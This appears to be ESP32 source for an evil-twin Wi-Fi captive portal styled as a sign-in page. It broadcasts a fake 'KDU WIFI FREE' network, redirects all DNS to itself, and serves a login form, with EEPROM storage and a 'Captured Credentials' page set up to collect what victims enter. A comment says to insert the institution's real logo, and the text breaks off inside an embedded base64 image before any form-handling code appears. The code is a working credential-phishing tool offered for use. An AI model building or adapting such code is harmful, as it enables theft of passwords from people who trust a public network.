// ESP32 WiFi Captive Portal - Google Sign-In Theme
// Ported and modified from ESP8266 version by 125K (github.com/125K)

#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <EEPROM.h>

// Default SSID name
const char* SSID_NAME = "KDU WIFI FREE";

#define CREDS_TITLE "Captured Credentials"
#define CLEAR_TITLE  "Cleared"

// ESP32 built-in LED is on pin 2
#ifndef BUILTIN_LED
#define BUILTIN_LED 2
#endif

const byte HTTP_CODE  = 200;
const byte DNS_PORT   = 53;
const byte TICK_TIMER = 1000;
IPAddress APIP(172, 0, 0, 1);

String allCreds   = "";
String currentSSID = "";

int initialCheckLocation = 20;
int credsStart = 30;
int credsEnd   = credsStart;

unsigned long bootTime=0, lastActivity=0, lastTick=0;
DNSServer dnsServer;
WebServer webServer(80);

// â”€â”€ helpers â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

String inputArg(String argName) {
  String a = webServer.arg(argName);
  a.replace("<","&lt;");
  a.replace(">","&gt;");
  return a.substring(0, 200);
}

// â”€â”€ Page builder â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

String pageBuilder(String bodyContent) {
  String css =
    "* { box-sizing: border-box; margin: 0; padding: 0; }"
    "body { font-family: Arial, sans-serif; background: #fff; display: flex; justify-content: center; padding-top: 10vh; }"
    ".container { width: 100%; max-width: 500px; padding: 20px; text-align: left; }"
    ".logo-container { text-align: left; margin-bottom: 40px; }"
    "h1 { font-size: 28px; color: #555; margin-bottom: 15px; font-weight: bold; }"
    "p { font-size: 16px; color: #666; margin-bottom: 30px; }"
    ".form-group { margin-bottom: 15px; display: flex; align-items: center; }"
    ".form-group label { width: 100px; font-size: 16px; color: #666; }"
    ".form-group input { flex: 1; padding: 6px 8px; font-size: 16px; border: 1px solid #aaa; max-width: 250px; outline: none; }"
    ".form-group input:focus { border-color: #337ab7; }"
    ".btn-container { margin-top: 20px; padding-left: 100px; }"
    ".btn { background: #337ab7; color: #fff; border: none; padding: 8px 16px; font-size: 15px; cursor: pointer; border-radius: 3px; }"
    ".btn:hover { background: #286090; }";

  return "<!DOCTYPE html><html><head>"
         "<meta charset='UTF-8'>"
         "<meta name='viewport' content='width=device-width,initial-scale=1'>"
         "<title>Authentication Required</title>"
         "<style>" + css + "</style></head>"
         "<body><div class='container'>" + bodyContent + "</div></body></html>";
}

// â”€â”€ page content functions â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

String logoHtml() {
  // Placeholder for KDU Logo - Replace the SVG below with an <img src='data:image/png;base64,..."> if you have the base64 string for the real logo
  return "<div class='logo-container'>"
         "<img src='data:image/png;base64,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